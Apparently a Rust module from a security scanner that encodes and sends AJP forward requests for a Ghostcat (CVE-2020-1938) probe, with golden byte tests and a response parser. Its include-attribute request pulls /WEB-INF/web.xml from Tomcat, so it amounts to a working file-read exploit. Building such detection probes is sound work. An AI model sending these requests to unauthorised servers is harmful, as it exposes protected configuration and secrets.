//! AJP/1.3 forward-request encoder, response reader and a minimal TCP client, for the
//! `GhostcatDifferential` probe (CVE-2020-1938). Std-socket only: no TLS, no new dependency.
//!
//! The byte format is **not from memory or a blog post**: the corrected, byte-verified client
//! `ajp5.py` (whose attribute codes were read out of the shipping Tomcat via
//! `javap -p -c org.apache.coyote.ajp.Constants`) is the reference, and the golden tests below
//! pin every byte, including the two historical encoder bugs that each failed as an *invisible
//! false negative* (the differential answered like a healthy page instead of erroring):
//!
//! 1. a `0x01 0x05` "version" prefix after the message-type byte makes the product misread
//!    0x050B as the URI length and answer nothing but a range error;
//! 2. a `0xFF` terminator after the header list makes the product's attribute loop stop before
//!    any include attribute is read, so the *ordinary home page* comes back with 200.
//!
//! Re-encoding is therefore reproducible byte-for-byte by construction: the encoder is a pure
//! function of (method, uri, query, port, attributes, secret), which is what lets verification
//! re-send the exact leg it recorded, where the HTTP raw-transport classes cannot.

use std::io::{Read, Write};
use std::net::{TcpStream, ToSocketAddrs};
use std::time::{Duration, Instant};

use sha2::Digest;
// `Sha256` is referenced as `sha2::Sha256` in the evidence builders; re-export the type under its path too.

/// AJP/1.3 protocol preamble for client->server messages (the forward request).
pub const AJP_MAGIC: &[u8; 2] = b"\x12\x34";
/// Preamble of every server->client (response) message.
pub const AJP_RESPONSE_MAGIC: &[u8; 2] = b"\x41\x42";
/// Forward-request message type.
pub const AJP_C_FORWARD_REQUEST: u8 = 0x02;
/// Attribute key: a servlet request attribute (name + value string pair).
pub const SC_A_REQ_ATTRIBUTE: u8 = 10;
/// Attribute key: the `AjpSecret`, present only when a secret is configured (Tomcat 9.0.31+).
pub const SC_A_SECRET: u8 = 12;
/// Attribute-list terminator: the single 0xFF byte that ends the attribute section.
pub const TERM: u8 = 0xFF;
/// Response data chunk message type.
pub const AJP_D_BODY: u8 = 0x03;
/// Response message-type header carrying the status code first.
pub const AJP_D_RESPONSE_HEADERS: u8 = 0x04;
/// End of response: a body chunk with zero bytes, or this message type in the data slot.
pub const AJP_D_END_RESPONSE: u8 = 0x05;
/// Default AJP connector port.
pub const DEFAULT_AJP_PORT: u16 = 8009;
/// Default protected resource the include differential reads (`ProbeOracle::GhostcatDifferential`).
pub const DEFAULT_PROBE_PATH: &str = "/WEB-INF/web.xml";

const CONNECT_TIMEOUT: Duration = Duration::from_secs(5);
const READ_TIMEOUT: Duration = Duration::from_secs(10);
/// Reading stops here: an answer longer than this cannot be judged (a truncated body cannot
/// support any claim about what it contained).
pub const RESPONSE_CAP: usize = 256 * 1024;

/// The largest length this encoder may write into a `u16` length-prefixed field.
const MAX_STR_FIELD: usize = 0xFFFF;

/// Wire form of a length-prefixed string: `u16be length + utf8 bytes + 0x00`. A value longer
/// than one `u16` length field can describe is rejected (empty) rather than written with a
/// truncated length: a wrong length prefix desynchronises the whole message, and every byte
/// after it is garbage the *product* reads as attributes (measured — the `01 05` version-byte
/// bug failed exactly this way, by mis-reading two bytes as a length).
fn str_field(bytes: &mut Vec<u8>, value: &str) {
    let v = value.as_bytes();
    if v.len() > MAX_STR_FIELD {
        return;
    }
    bytes.extend_from_slice(&(v.len() as u16).to_be_bytes());
    bytes.extend_from_slice(v);
    bytes.push(0);
}

pub struct ForwardRequest {
    pub method: u8,
    pub uri: String,
    pub query_string: String,
    /// HTTP port the forward pretends to arrive on (logged/echoed by the product, not security-relevant).
    pub port: u16,
    /// Servlet attributes to set, each sent as `SC_A_REQ_ATTRIBUTE` + name + value.
    pub attributes: Vec<(String, String)>,
    /// `SC_A_SECRET` value, sent only when `Some`.
    pub secret: Option<String>,
}

impl ForwardRequest {
    /// Encode a complete forward-request message, including the `\x12\x41` magic and the
    /// `u16be` body length. The method is deliberately the AJP verb byte, matching the
    /// reference client: `GET` (0x02) forwards the URI as-is.
    pub fn encode(&self) -> Vec<u8> {
        let mut inner = Vec::with_capacity(128);
        inner.push(AJP_C_FORWARD_REQUEST);
        // AJP verb byte for the forwarded HTTP method (GET = 0x02).
        inner.push(self.method);
        str_field(&mut inner, &self.uri);
        str_field(&mut inner, &self.query_string);
        str_field(&mut inner, "127.0.0.1");
        str_field(&mut inner, "localhost");
        str_field(&mut inner, "localhost");
        inner.extend_from_slice(&self.port.to_be_bytes());
        inner.push(0); // is_ssl
        // Exactly one header: Host (the only name the product's attribute check inspects).
        inner.extend_from_slice(&1u16.to_be_bytes());
        str_field(&mut inner, "Host");
        str_field(&mut inner, "localhost");
        // Attributes ride SC_A_REQ_ATTRIBUTE as name+value strings; the terminator is a 0xFF
        // *byte, not a 0xFF-length field*.
        for (k, v) in &self.attributes {
            inner.push(SC_A_REQ_ATTRIBUTE);
            str_field(&mut inner, k);
            str_field(&mut inner, v);
        }
        if let Some(s) = &self.secret {
            inner.push(SC_A_SECRET);
            str_field(&mut inner, s);
        }
        inner.push(TERM);
        if inner.len() > MAX_STR_FIELD {
            // A message this big cannot carry a correct `u16` frame length; sending a
            // truncated length would be the same desynchronising bug as above.
            return Vec::new();
        }
        let mut out = Vec::with_capacity(inner.len() + 3);
        out.extend_from_slice(AJP_MAGIC);
        out.extend_from_slice(&(inner.len() as u16).to_be_bytes());
        out.extend_from_slice(&inner);
        out
    }
}

/// An AJP response as the judge needs it.
#[derive(Debug)]
pub struct AjpResponse {
    pub status: u16,
    pub headers: Vec<(String, String)>,
    pub body: Vec<u8>,
    pub latency_ms: u64,
}

impl AjpResponse {
    pub fn body_str(&self) -> String {
        String::from_utf8_lossy(&self.body).into_owned()
    }
}

#[derive(Debug)]
pub enum AjpIo {
    Response(AjpResponse),
    /// The TCP connect itself failed (port closed / refused).
    Unreachable(String),
    /// Connected but the bytes back did not parse as an AJP response within the cap.
    Malformed(String),
}

/// The three legs of the include differential, recorded for the judge. Each leg keeps only what
/// a content comparison needs (`GhostcatLeg` in `oracle::types`): a refused connection or
/// unparseable reply becomes a `transport` note instead of a fabricated response — a leg that
/// never answered cannot be part of the differential, and the judge reads that honestly.
/// Replay re-encodes deterministically (the encoder is pure), so none of this struct is
/// re-sent: verification rebuilds the `ForwardRequest`s from the variant and compares responses.
#[derive(Debug, Clone, Default)]
pub struct AjpLeg {
    pub transport: Option<String>,
    pub status: u16,
    pub body_len: usize,
    pub body_sha256: String,
    pub first_bytes: String,
}

/// The three legs, in send order. `None` leg = not recorded (refused budget, refused
/// connection, unparseable reply); the caller's judge treats that as "cannot measure",
/// never as a clean result.
#[derive(Debug, Clone, Default)]
pub struct AjpEvidence {
    pub baseline: Option<AjpLeg>,
    pub control: Option<AjpLeg>,
    pub primary: Option<AjpLeg>,
}

/// A leg that never answered: its own note and no status — `None`, so the judge reads
/// the differential as "not measured", not as a 200 or a 403.
/// The include-request attribute pair, in the measured order (servlet_path, path_info,
/// request_uri) the corrected reference client sends. `serve` is the forward's own path,
/// `include` is what the include leg tells the servlet to splice in.
pub fn include_attrs(serve: &str, include: &str) -> Vec<(String, String)> {
    vec![
        (
            "javax.servlet.include.servlet_path".to_string(),
            String::new(),
        ),
        (
            "javax.servlet.include.path_info".to_string(),
            include.to_string(),
        ),
        (
            "javax.servlet.include.request_uri".to_string(),
            serve.to_string(),
        ),
    ]
}

pub fn leg_from_io(io: &AjpIo) -> AjpLeg {
    match io {
        AjpIo::Response(r) => {
            let digest = sha2::Sha256::digest(&r.body);
            AjpLeg {
                transport: None,
                status: r.status,
                body_len: r.body.len(),
                body_sha256: digest.iter().map(|b| format!("{b:02x}")).collect(),
                first_bytes: lossy_head(&r.body, 48),
            }
        }
        AjpIo::Unreachable(msg) => AjpLeg {
            transport: Some(msg.clone()),
            ..Default::default()
        },
        AjpIo::Malformed(msg) => AjpLeg {
            transport: Some(msg.clone()),
            ..Default::default()
        },
    }
}

/// First 48 bytes as UTF-8 (lossy), NUL-substituted so a descriptor's opening tag survives
/// byte-identity comparisons in tests.
fn lossy_head(b: &[u8], n: usize) -> String {
    let s = String::from_utf8_lossy(&b[..n.min(b.len())]).into_owned();
    s.replace('\0', "␀")
}

/// Connect + send + parse, one leg. Never blocks past the two timeouts above.
pub fn send_forward(host: &str, port: u16, req: &ForwardRequest) -> AjpIo {
    let started = Instant::now();
    let addr = match (host, port).to_socket_addrs() {
        Ok(mut a) => a.next().ok_or_else(|| "no socket address".to_string()),
        Err(e) => return AjpIo::Unreachable(format!("dns: {e}")),
    };
    let addr = match addr {
        Ok(a) => a,
        Err(e) => return AjpIo::Unreachable(e),
    };
    let mut stream = match TcpStream::connect_timeout(&addr, CONNECT_TIMEOUT) {
        Ok(s) => s,
        Err(e) => return AjpIo::Unreachable(format!("connect: {e}")),
    };
    let _ = stream.set_read_timeout(Some(READ_TIMEOUT));
    let _ = stream.set_write_timeout(Some(READ_TIMEOUT));
    if stream.write_all(&req.encode()).is_err() {
        return AjpIo::Unreachable("write failed".into());
    }
    let bytes = read_response(&mut stream);
    let latency_ms = started.elapsed().as_millis() as u64;
    match bytes {
        Ok(raw) => parse_response(raw, latency_ms),
        Err(e) => AjpIo::Malformed(format!("read: {e}")),
    }
}

/// Did the connector *accept a TCP connection*? The only openness test this lane uses.
///
/// It is a measurement of the socket, never an inference: it reads no bytes, so no banner,
/// status line, or response word can satisfy it. Doctrine R1: the differential ships only when
/// the port is confirmed open by a prior connection attempt, and "open" here means exactly one
/// thing — `TcpStream::connect_timeout` returned Ok. A closed/refused/filtered port is `false`,
/// the probe is dropped as *not evaluated*, and no leg is ever sent.
pub fn connector_open(host: &str, port: u16) -> bool {
    let Ok(mut addrs) = (host, port).to_socket_addrs() else {
        return false;
    };
    let Some(addr) = addrs.next() else {
        return false;
    };
    TcpStream::connect_timeout(&addr, CONNECT_TIMEOUT).is_ok()
}

fn read_response(stream: &mut TcpStream) -> Result<Vec<u8>, String> {
    let mut buf = Vec::new();
    let mut tmp = [0u8; 8192];
    loop {
        if buf.len() > RESPONSE_CAP {
            return Err("response exceeded the read cap".into());
        }
        let n = stream.read(&mut tmp).map_err(|e| e.to_string())?;
        if n == 0 {
            break;
        }
        buf.extend_from_slice(&tmp[..n]);
    }
    Ok(buf)
}

/// Parse the AB-framed message stream. Terminates on an end-response, on the stream closing
/// cleanly after a complete body, or on a framing error.
fn parse_response(raw: Vec<u8>, latency_ms: u64) -> AjpIo {
    let mut pos = 0usize;
    let mut status: Option<u16> = None;
    let mut headers: Vec<(String, String)> = Vec::new();
    let mut body: Vec<u8> = Vec::new();
    loop {
        if pos + 4 > raw.len() {
            if body.is_empty() && status.is_none() {
                return AjpIo::Malformed("truncated: no complete response header block".into());
            }
            // Body already complete or absent: treat clean close as done.
            break;
        }
        if &raw[pos..pos + 2] != AJP_RESPONSE_MAGIC {
            return AjpIo::Malformed(format!("bad AB prefix at offset {pos}"));
        }
        let len = u16::from_be_bytes([raw[pos + 2], raw[pos + 3]]) as usize;
        pos += 4;
        if pos + len > raw.len() {
            return AjpIo::Malformed("truncated message".into());
        }
        let msg = &raw[pos..pos + len];
        pos += len;
        if msg.is_empty() {
            return AjpIo::Malformed("empty AJP message".into());
        }
        let first = msg[0];
        match first {
            // 0x03 body chunk, 0x04 response headers (status + header block), 0x05 end of response.
            AJP_D_BODY => {
                // A 2-byte chunk length needs a message at least 3 bytes long: indexing
                // msg[1..3] without this check panics on a 1- or 2-byte body message, and the
                // parser reads *untrusted socket bytes*.
                if msg.len() < 3 {
                    return AjpIo::Malformed("body message with no chunk length".into());
                }
                let n = u16::from_be_bytes([msg[1], msg[2]]) as usize;
                if 3 + n > msg.len() {
                    return AjpIo::Malformed("body chunk longer than its message".into());
                }
                body.extend_from_slice(&msg[3..3 + n]);
            }
            AJP_D_RESPONSE_HEADERS => {
                if msg.len() < 3 {
                    return AjpIo::Malformed("header message with no status".into());
                }
                status = Some(u16::from_be_bytes([msg[1], msg[2]]));
                let mut p = 3usize;
                while p < msg.len() && msg[p] != 0xFF {
                    if p + 2 > msg.len() {
                        return AjpIo::Malformed("truncated header name".into());
                    }
                    let hl = u16::from_be_bytes([msg[p], msg[p + 1]]) as usize;
                    p += 2;
                    if p + hl + 1 + 2 > msg.len() {
                        return AjpIo::Malformed("truncated header value".into());
                    }
                    let name = String::from_utf8_lossy(&msg[p..p + hl]).into_owned();
                    p += hl + 1;
                    let vl = u16::from_be_bytes([msg[p], msg[p + 1]]) as usize;
                    p += 2;
                    if p + vl + 1 > msg.len() {
                        return AjpIo::Malformed("truncated header value bytes".into());
                    }
                    let value = String::from_utf8_lossy(&msg[p..p + vl]).into_owned();
                    p += vl + 1;
                    headers.push((name, value));
                }
            }
            // End of response: nothing more to read. On some Tomcat builds the stream simply
            // closes after the last body chunk instead (handled by the clean-close branch);
            // both were observed in the measured product evidence.
            AJP_D_END_RESPONSE => break,
            other => return AjpIo::Malformed(format!("unknown message type {other:#x}")),
        }
    }
    let Some(s) = status else {
        return AjpIo::Malformed("no status line in the AJP response".into());
    };
    AjpIo::Response(AjpResponse {
        status: s,
        headers,
        body,
        latency_ms,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn bare() -> ForwardRequest {
        ForwardRequest {
            method: 0x02, // GET
            uri: "/index.jsp".into(),
            query_string: "/index.jsp".into(),
            port: 8009,
            attributes: Vec::new(),
            secret: None,
        }
    }

    /// A length-prefixed string the way the reference client writes it.
    fn lstr(v: &str) -> Vec<u8> {
        let mut out = (v.len() as u16).to_be_bytes().to_vec();
        out.extend_from_slice(v.as_bytes());
        out.push(0);
        out
    }

    /// The byte-exact golden: the bare forward request must be the reference client's
    /// `ajp5.py forward(serve, serve, [])` output to the byte. Field order is pinned against
    /// `javap -c AjpProcessor` (method, uri, query, addr, host, name, port, is_ssl, headers).
    #[test]
    fn golden_bare_forward_request_bytes() {
        let mut expect = Vec::new();
        expect.extend_from_slice(b"\x12\x34");
        let mut inner = Vec::new();
        inner.push(0x02); // FORWARD_REQUEST
        inner.push(0x02); // GET
        inner.extend_from_slice(&lstr("/index.jsp"));
        inner.extend_from_slice(&lstr("/index.jsp"));
        inner.extend_from_slice(&lstr("127.0.0.1"));
        inner.extend_from_slice(&lstr("localhost"));
        inner.extend_from_slice(&lstr("localhost"));
        inner.extend_from_slice(&8009u16.to_be_bytes());
        inner.push(0); // is_ssl
        inner.extend_from_slice(&1u16.to_be_bytes()); // one header
        inner.extend_from_slice(&lstr("Host"));
        inner.extend_from_slice(&lstr("localhost"));
        inner.push(0xFF); // attribute terminator
        expect.extend_from_slice(&(inner.len() as u16).to_be_bytes());
        expect.extend_from_slice(&inner);
        let got = bare().encode();
        assert_eq!(
            got, expect,
            "byte-exact mismatch against the reference encoder"
        );
        assert_eq!(got.len(), expect.len());
    }

    /// The include-attribute forward: three SC_A_REQ_ATTRIBUTE name/value pairs in the
    /// measured order (servlet_path, path_info, request_uri), no secret.
    #[test]
    fn golden_include_forward_request_bytes() {
        let req = ForwardRequest {
            method: 0x02,
            uri: "/index.jsp".into(),
            query_string: "/index.jsp".into(),
            port: 8009,
            attributes: vec![
                ("javax.servlet.include.servlet_path".into(), "".into()),
                (
                    "javax.servlet.include.path_info".into(),
                    "/WEB-INF/web.xml".into(),
                ),
                (
                    "javax.servlet.include.request_uri".into(),
                    "/index.jsp".into(),
                ),
            ],
            secret: None,
        };
        let expect = bare().encode();
        let term = 0xFFu8;
        let mut attrs: Vec<u8> = Vec::new();
        for (k, v) in req.attributes.clone() {
            attrs.push(SC_A_REQ_ATTRIBUTE);
            attrs.extend_from_slice(&lstr(&k));
            attrs.extend_from_slice(&lstr(&v));
        }
        // Rebuild: same bare message with the attribute bytes spliced before the terminator.
        let mut inner = Vec::new();
        inner.push(0x02);
        inner.push(0x02);
        inner.extend_from_slice(&lstr("/index.jsp"));
        inner.extend_from_slice(&lstr("/index.jsp"));
        inner.extend_from_slice(&lstr("127.0.0.1"));
        inner.extend_from_slice(&lstr("localhost"));
        inner.extend_from_slice(&lstr("localhost"));
        inner.extend_from_slice(&8009u16.to_be_bytes());
        inner.push(0);
        inner.extend_from_slice(&1u16.to_be_bytes());
        inner.extend_from_slice(&lstr("Host"));
        inner.extend_from_slice(&lstr("localhost"));
        inner.extend_from_slice(&attrs);
        inner.push(term);
        let mut expect2 = Vec::new();
        expect2.extend_from_slice(b"\x12\x34");
        expect2.extend_from_slice(&(inner.len() as u16).to_be_bytes());
        expect2.extend_from_slice(&inner);
        assert_eq!(
            req.encode(),
            expect2,
            "include request differs from the reference"
        );
        let _ = expect;
    }

    /// SC_A_SECRET rides its own code byte and only appears when configured.
    #[test]
    fn secret_attribute_only_when_configured() {
        let mut req = bare();
        let no_secret = req.encode();
        assert!(
            !no_secret.contains(&SC_A_SECRET),
            "no secret: no SC_A_SECRET byte"
        );
        req.secret = Some("readyhai-test".into());
        let with_secret = req.encode();
        let at = with_secret.iter().position(|&x| x == SC_A_SECRET).unwrap();
        assert_eq!(
            &with_secret[at + 1..at + 1 + lstr("readyhai-test").len()],
            lstr("readyhai-test").as_slice()
        );
    }

    /// The wire bytes measured this session from the reference client itself:
    /// `$RRH/ajp5.py forward(...)`, dumped as hex (bare = `forward("/index.jsp","/index.jsp",[])`,
    /// include = the three measured attribute pairs, secret = one attribute + `--secret
    /// readyhai-test`). This is the only golden that cannot drift with the test's own logic:
    /// the expected bytes were produced by a *different implementation* (the Python client whose
    /// output the product measurement was taken with), so encoder and test share no bug.
    fn unhex(s: &str) -> Vec<u8> {
        (0..s.len())
            .step_by(2)
            .map(|i| u8::from_str_radix(&s[i..i + 2], 16).unwrap_or(0))
            .collect()
    }

    #[test]
    fn golden_bytes_match_the_measured_reference_client_output() {
        let bare_expect = "123400590202000a2f696e6465782e6a737000000a2f696e6465782e6a73700000\
            093132372e302e302e310000096c6f63616c686f73740000096c6f63616c686f7374001f490000010\
            004486f73740000096c6f63616c686f737400ff";
        assert_eq!(bare().encode(), unhex(bare_expect));

        let inc_expect = "123400ea0202000a2f696e6465782e6a737000000a2f696e6465782e6a73700000\
            093132372e302e302e310000096c6f63616c686f73740000096c6f63616c686f7374001f490000010\
            004486f73740000096c6f63616c686f7374000a00226a617661782e736572766c65742e696e636c75\
            64652e736572766c65745f70617468000000000a001f6a617661782e736572766c65742e696e636c7\
            564652e706174685f696e666f0000102f5745422d494e462f7765622e786d6c000a00216a61766178\
            2e736572766c65742e696e636c7564652e726571756573745f75726900000a2f696e6465782e6a737000ff";
        let include = ForwardRequest {
            method: 0x02,
            uri: "/index.jsp".into(),
            query_string: "/index.jsp".into(),
            port: 8009,
            attributes: include_attrs("/index.jsp", "/WEB-INF/web.xml"),
            secret: None,
        };
        assert_eq!(include.encode(), unhex(inc_expect));

        let sec_expect = "123400930202000a2f696e6465782e6a737000000a2f696e6465782e6a73700000\
            093132372e302e302e310000096c6f63616c686f73740000096c6f63616c686f7374001f490000010\
            004486f73740000096c6f63616c686f7374000a00226a617661782e736572766c65742e696e636c75\
            64652e736572766c65745f70617468000000000c000d72656164796861692d7465737400ff";
        let with_secret = ForwardRequest {
            method: 0x02,
            uri: "/index.jsp".into(),
            query_string: "/index.jsp".into(),
            port: 8009,
            attributes: vec![("javax.servlet.include.servlet_path".into(), String::new())],
            secret: Some("readyhai-test".into()),
        };
        assert_eq!(with_secret.encode(), unhex(sec_expect));
    }

    /// Trap #1, the reference client's own first bug: a `0x01 0x05` version prefix makes the
    /// product read 0x050B as the URI length and answer nothing but a range error. The golden
    /// must not contain the pair anywhere.
    #[test]
    fn trap_no_version_prefix_bytes() {
        let b = bare().encode();
        assert!(
            !b.windows(2).any(|w| w == [0x01, 0x05]),
            "a 0x01 0x05 version prefix is present; the reference encoder writes no version field"
        );
    }

    /// Trap #2, the second bug: a 0xFF terminator after the header list (so the product's
    /// attribute loop stops before reading any include attribute and answers the home page 200
    /// — indistinguishable from "not vulnerable"). With no attributes and no secret the only
    /// 0xFF in the whole message is the terminator at the last byte; with attributes, exactly
    /// one more 0xFF-free message, still terminated by a single trailing 0xFF.
    #[test]
    fn trap_single_terminator_at_end() {
        for req in [
            bare(),
            ForwardRequest {
                method: 0x02,
                uri: "/x".into(),
                query_string: "/x".into(),
                port: 8009,
                attributes: vec![(
                    "javax.servlet.include.path_info".into(),
                    "/WEB-INF/web.xml".into(),
                )],
                secret: None,
            },
        ] {
            let b = req.encode();
            let ffs: Vec<usize> = b
                .iter()
                .enumerate()
                .filter(|&(_, &x)| x == 0xFF)
                .map(|(i, _)| i)
                .collect();
            assert_eq!(
                ffs.len(),
                1,
                "exactly one terminator, none after the header list; got {ffs:?}"
            );
            assert_eq!(
                ffs[0],
                b.len() - 1,
                "the terminator must be the message's final byte"
            );
        }
    }

    fn frame(out: &mut Vec<u8>, payload: &[u8]) {
        out.extend_from_slice(b"AB");
        out.extend_from_slice(&(payload.len() as u16).to_be_bytes());
        out.extend_from_slice(payload);
    }

    /// A full response stream: status+headers, one body chunk, end marker.
    #[test]
    fn parse_status_headers_and_body() {
        let mut hdr = vec![AJP_D_RESPONSE_HEADERS, 0x01, 0x2c]; // 300
        let push_h = |m: &mut Vec<u8>, n: &str, v: &str| {
            m.extend_from_slice(&(n.len() as u16).to_be_bytes());
            m.extend_from_slice(n.as_bytes());
            m.push(0);
            m.extend_from_slice(&(v.len() as u16).to_be_bytes());
            m.extend_from_slice(v.as_bytes());
            m.push(0);
        };
        push_h(&mut hdr, "Content-Type", "text/xml");
        hdr.push(0xFF);
        let body = b"<?xml version=\"1.0\"?><web-app";
        let mut blk = vec![AJP_D_BODY];
        blk.extend_from_slice(&(body.len() as u16).to_be_bytes());
        blk.extend_from_slice(body);
        let mut full = Vec::new();
        frame(&mut full, &hdr);
        frame(&mut full, &blk);
        frame(&mut full, &[AJP_D_END_RESPONSE, 0, 0]);
        match parse_response(full, 7) {
            AjpIo::Response(r) => {
                assert_eq!(r.status, 300);
                assert!(
                    r.headers
                        .iter()
                        .any(|(k, v)| k == "Content-Type" && v == "text/xml")
                );
                assert_eq!(r.body, body);
                assert_eq!(r.latency_ms, 7);
            }
            other => panic!("expected a parsed response, got {other:?}"),
        }
    }

    /// The product's alternative terminator: it may close the stream after the last chunk
    /// instead of sending a 0x05. A clean close still yields the parsed response.
    #[test]
    fn parse_clean_close_without_end_marker() {
        let mut hdr = vec![AJP_D_RESPONSE_HEADERS, 0x01, 0x2c];
        hdr.push(0xFF);
        let body = b"<web-app";
        let mut blk = vec![AJP_D_BODY];
        blk.extend_from_slice(&(body.len() as u16).to_be_bytes());
        blk.extend_from_slice(body);
        let mut full = Vec::new();
        frame(&mut full, &hdr);
        frame(&mut full, &blk);
        match parse_response(full, 3) {
            AjpIo::Response(r) => {
                assert_eq!(r.status, 300);
                assert_eq!(r.body, body);
            }
            other => panic!("expected a parsed response, got {other:?}"),
        }
    }

    /// A 1-byte `0x03` message carries no 2-byte chunk length. Indexing `msg[1..3]` without a
    /// length guard panics on hostile socket bytes; it must be a `Malformed`, not a panic.
    #[test]
    fn short_body_message_is_malformed_not_a_panic() {
        for payload in [vec![AJP_D_BODY], vec![AJP_D_BODY, 0x05]] {
            let mut full = Vec::new();
            frame(&mut full, &payload);
            assert!(
                matches!(parse_response(full, 0), AjpIo::Malformed(_)),
                "short body message {payload:?} must be Malformed"
            );
        }
    }

    #[test]
    fn bad_prefix_and_truncation_are_malformed() {
        let mut full = Vec::new();
        full.extend_from_slice(b"\x12\x34"); // not an AB response frame
        full.extend_from_slice(&0u16.to_be_bytes());
        assert!(matches!(parse_response(full, 0), AjpIo::Malformed(_)));
        // Truncated mid-header-message.
        let hdr = vec![AJP_D_RESPONSE_HEADERS, 0x01, 0x2c];
        let mut full = Vec::new();
        frame(&mut full, &hdr);
        let blk = vec![AJP_D_BODY, 0x00, 0x05, 0x01]; // declares 5 bytes, has 1
        frame(&mut full, &blk);
        assert!(matches!(parse_response(full, 0), AjpIo::Malformed(_)));
    }
}
